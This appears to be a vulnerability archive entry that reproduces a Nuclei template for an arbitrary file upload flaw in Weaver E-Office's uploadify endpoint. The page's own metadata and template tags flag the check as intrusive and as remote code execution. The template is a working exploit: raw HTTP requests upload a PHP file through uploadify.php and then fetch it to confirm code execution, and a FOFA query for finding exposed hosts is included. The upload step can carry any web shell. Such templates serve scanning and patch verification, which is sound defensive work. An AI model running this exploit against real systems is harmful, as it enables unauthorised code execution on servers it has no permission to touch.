---
title: 'weaver-uploadify-file-upload: OA E-Office Uploadify - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: Weaver Uploadify
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-uploadify-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/jp8bl5AeV6cGpzJxmU1izWcNYochk_mxATUJjxts_4tgcJLepKdvnXY-fVRd-Vj1q9wiNAVBhFIj3v0cELPHnxpCgb_J0VJugsZdcoocafsN
references:
- https://nvd.nist.gov/vuln/detail/CVE-2023-2648
- https://vuldb.com/vuln/228777
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-jquery-file-upload.yaml
- https://s4e.io/tools/e-office-arbitrary-file-upload
- https://pentest-tools.com/vulnerabilities-exploits/weaver-e-office-95-remote-code-execution_3156
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/oa/%E6%B3%9B%E5%BE%AEOA-E-Office-uploadify-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20OfficeServer.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://app.opencve.io/cve/?vendor=weaver
- https://www.vulncheck.com/advisories/weaver-e-office-10-0-20221201-unauthenticated-arbitrary-file-read-via-xmlrpcservlet
---

# weaver-uploadify-file-upload: OA E-Office Uploadify - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jp8bl5AeV6cGpzJxmU1izWcNYochk_mxATUJjxts_4tgcJLepKdvnXY-fVRd-Vj1q9wiNAVBhFIj3v0cELPHnxpCgb_J0VJugsZdcoocafsN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver Uploadify
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OA E-Office Uploadify is vulnerable to arbitrary file upload.

## PoC

```yaml
id: weaver-uploadify-file-upload

info:
  name: OA E-Office Uploadify - Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: OA E-Office Uploadify is vulnerable to arbitrary file upload.
  reference:
    - https://github.com/w-digital-scanner/w9scan/blob/master/plugins/weaver_oa/2158.py
  classification:
    cpe: cpe:2.3:a:weaver:e-office:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 3
    vendor: weaver
    product: e-office
    fofa-query: app="泛微-EOffice"
  tags: weaver,e-office,oa,intrusive,rce,fileupload,vuln
variables:
  filename: "{{to_lower(rand_base(5))}}"
  string: "weaver-uploadify-file-upload"

http:
  - raw:
      - |
        GET /general/weibo/javascript/uploadify/uploadify.php HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /general/weibo/javascript/uploadify/uploadify.php HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
        Accept: */*
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryjetvpuye
        Accept-Encoding: gzip

        ------WebKitFormBoundaryjetvpuye
        Content-Disposition: form-data; name="Filedata"; filename="{{filename}}.php"
        Content-Type: application/octet-stream

        <?php echo md5("{{string}}");unlink(__FILE__);?>
        ------WebKitFormBoundaryjetvpuye--
      - |
        GET /attachment/personal/_temp.php HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "contains(body_2, 'imageSrc') && contains(body_2, 'height')"
        condition: and

      - type: word
        part: body_3
        words:
          - '{{md5(string)}}'
# digest: 490a0046304402207c1cbffcc62b607e2e57571289525462ffeefcb24f05ad42bd5b49498afcfd0402204bd55419b3aa748adedd317577d2ca76d3fdcdb110e3a6e4a1f2793b9d115fbd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-uploadify-file-upload-oa-e-office-uploadify-arbitrary-file-upload.yaml`](../../pocs/2025/2025_weaver-uploadify-file-upload-oa-e-office-uploadify-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-uploadify-file-upload.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2023-2648
- https://vuldb.com/vuln/228777
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-jquery-file-upload.yaml
- https://s4e.io/tools/e-office-arbitrary-file-upload
- https://pentest-tools.com/vulnerabilities-exploits/weaver-e-office-95-remote-code-execution_3156
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/oa/%E6%B3%9B%E5%BE%AEOA-E-Office-uploadify-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20OfficeServer.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://app.opencve.io/cve/?vendor=weaver
- https://www.vulncheck.com/advisories/weaver-e-office-10-0-20221201-unauthenticated-arbitrary-file-read-via-xmlrpcservlet
